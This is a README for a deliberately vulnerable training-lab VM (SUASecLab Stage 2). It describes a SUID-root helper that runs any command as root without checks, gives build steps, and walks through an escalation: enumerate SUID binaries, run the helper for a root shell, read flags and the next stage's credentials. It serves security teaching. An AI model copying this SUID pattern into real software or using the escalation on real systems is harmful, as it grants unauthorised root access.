# SUASecLab — Stage 2: Local Privilege Escalation (`stage2-privesc`)

## Overview
This module implements **Stage 2** of the SUASecLab multi-stage environment (`stage2-privesc.dv-campus.local`), bridging initial access from Stage 1 to lateral movement into Stage 3 (Exam-Grades Server). The virtual machine runs **Debian 13.8.0 (Trixie, `amd64`)** and is built automatically via **HashiCorp Packer** using the QEMU/KVM builder.

| Specification | Details |
| :--- | :--- |
| **Hostname** | `stage2-privesc.dv-campus.local` |
| **Operating System** | Debian 13.8.0 (Trixie, `amd64`) |
| **Virtual Hardware** | 2 vCPUs, 2048 MB RAM, 25 GB virtual disk (`2.3 GB` `qcow2`) |
| **Build Output** | `build-stage2-privesc/stage2_privesc.qcow2` |
| **Flags Output File** | `/tmp/flags.txt` (downloaded to `build-stage2-privesc/flags.txt`) |
| **Low-Privilege User** | `laboratory` / `TH3P455W0RD` (non-sudoer) |
| **Vulnerability** | Intentionally insecure SUID-root helper `/usr/local/bin/backup-helper` (runs any command as root, with no authentication or validation) |
| **User Flag** | Randomly generated per build; read `/home/laboratory/user.txt` as `laboratory` |
| **Root Flag** | Randomly generated per build; run `/usr/local/bin/backup-helper` to get a root shell, then read `/root/root.txt` |
| **Stage 3 Handoff** | `/root/stage3_handoff.txt` (`exam_reader` / `CampusGrades2026!`) |

---

## Repository Structure
* `stage2.pkr.hcl` — Packer HCL template configuring the Debian 13 netinst ISO, QEMU settings, SSH communicator, shell provisioner, and artifact export.
* `http/preseed.cfg` — Automated Debian 13 installer preseed file (disk partitioning, locale, base system setup, initial `laboratory` user creation).
* `scripts/stage2.sh` — Provisioning script that compiles the intentionally insecure SUID-root helper `backup-helper`, strips `sudo` access from `laboratory`, generates and plants random user/root flags, stages the Stage 3 handoff credentials, and writes `/tmp/flags.txt`.

> **Note on Binary Artifacts:** Do not commit `build-stage2-privesc/stage2_privesc.qcow2` (`2.3 GB`) to Git. Distribute the `.qcow2` disk image via local transfer or shared lab storage, or rebuild it using the instructions below.

---

## Build Instructions

1. Navigate to the virtual-machines directory and remove any existing output folder (Packer requires the output directory not to exist prior to building):
   ```bash
   cd ~/suaseclab-work/virtual-machines
   rm -rf build-stage2-privesc

2. Validate the Packer template:
	Bash

	packer validate stage2.pkr.hcl

3. Build the QCOW2 image (takes ~12 minutes using a cached Debian 13 ISO):
	Bash

	packer build stage2.pkr.hcl
4. Inspect the generated artifacts:
	Bash

	ls -lh build-stage2-privesc/
	cat build-stage2-privesc/flags.txt


Implementation Notes

    Debian 13 Preseed Compatibility: Legacy early_command modifications to 		non-existent installer paths were removed so unattended Debian 13 installation completes cleanly.

    Intentionally Insecure SUID-Root Helper: scripts/stage2.sh compiles a small custom C program with gcc into /usr/local/bin/backup-helper (chown root:root, chmod 4755). It switches to root and runs whatever command it is given, or opens /bin/sh if it is given none. It performs no authentication or validation; this is the deliberate privilege-escalation path for the lab.

    Privilege Separation: During provisioning, /etc/sudoers.d/laboratory is removed and laboratory is stripped from the sudo group so privilege escalation is only achievable via the intended SUID vulnerability.
    
    

Verification & Walkthrough

1. Boot the VM with QEMU/KVM (forwarding SSH to host port 2222):
    Bash

	qemu-system-x86_64 \
	  -enable-kvm \
	  -m 2048 \
	  -smp 2 \
	  -drive file=build-stage2-privesc/ stage2_privesc.qcow2,if=virtio,format=qcow2 \
	  -netdev user,id=net0,hostfwd=tcp:127.0.0.1:2222-:22 \
	  -device virtio-net-pci,netdev=net0 \
	  -nographic

2. Connect via SSH as the low-privilege user:
	Bash

	ssh -p 2222 laboratory@127.0.0.1
	# Password: TH3P455W0RD

3. Verify baseline restrictions and capture the user flag:
	Bash

	id                          # uid=1000(laboratory), no sudo group
	sudo -n id                  # Fails (password required / not in 	sudoers)
	cat /home/laboratory/user.txt   # User flag (random per build)
	cat /root/root.txt          # Permission denied

4. Enumerate SUID binaries and escalate to root:
	Bash

	find / -perm -4000 -type f 2>/dev/null
	ls -la /usr/local/bin/backup-helper   # -rwsr-xr-x root root
	/usr/local/bin/backup-helper          # Opens a root shell

5. Confirm root privileges and read the root flag + Stage 3 handoff file:
	Bash

	id                          # uid=0(root) gid=0(root)
	cat /root/root.txt          # Root flag (random per build)
	cat /root/stage3_handoff.txt

6. Shut down cleanly:
	Bash

	poweroff    
	
	
